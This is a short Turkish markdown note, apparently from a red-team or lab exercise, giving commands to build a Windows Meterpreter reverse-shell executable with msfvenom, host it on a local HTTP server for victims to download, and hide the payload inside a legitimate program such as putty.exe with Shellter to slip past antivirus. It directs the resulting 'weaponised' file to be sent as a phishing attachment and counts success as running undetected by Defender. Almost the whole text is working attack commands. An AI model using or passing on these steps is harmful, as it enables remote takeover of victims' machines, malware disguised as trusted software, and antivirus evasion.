# Payload üretimi (5.2)

> Not: `.gitignore` `*.exe`'yi dışlar — ikili repoya girmez, komutla yeniden üretilir.

## Ham Meterpreter reverse_tcp (Windows x64)
```bash
cd ~/Desktop/meta
msfvenom -p windows/x64/meterpreter/reverse_tcp \
  LHOST=192.168.4.155 LPORT=9001 -f exe -o reverse.exe
```
Kurbana servis (ayrı terminal) — **port 8000** (80'i GoPhish kullanıyor):
```bash
cd ~/Desktop/meta && python3 -m http.server 8000
# indirme URL'i: http://192.168.4.155:8000/reverse.exe
```

## AV atlatma — Shellter (opsiyonel, "evasão" başlığını güçlendirir)
```bash
sudo apt install shellter
sudo dpkg --add-architecture i386 && sudo apt install wine32:i386 -y
cd /usr/share/windows-resources/shellter
sudo wine shellter.exe
#  Auto mode (A) → hedef PE:  /usr/share/windows-resources/binaries/... veya kendi putty.exe
#  → payload: (L) listed → 1) meterpreter_reverse_tcp → LHOST=192.168.4.155 LPORT=9001
```
Çıkan "silahlı" exe'yi phishing ekinde/HTTP'de kullan. MITRE: T1027 / T1036.
Doğrulama (imza değişti mi): kurbanda Defender'a takılmadan indi/çalıştıysa başarılı.
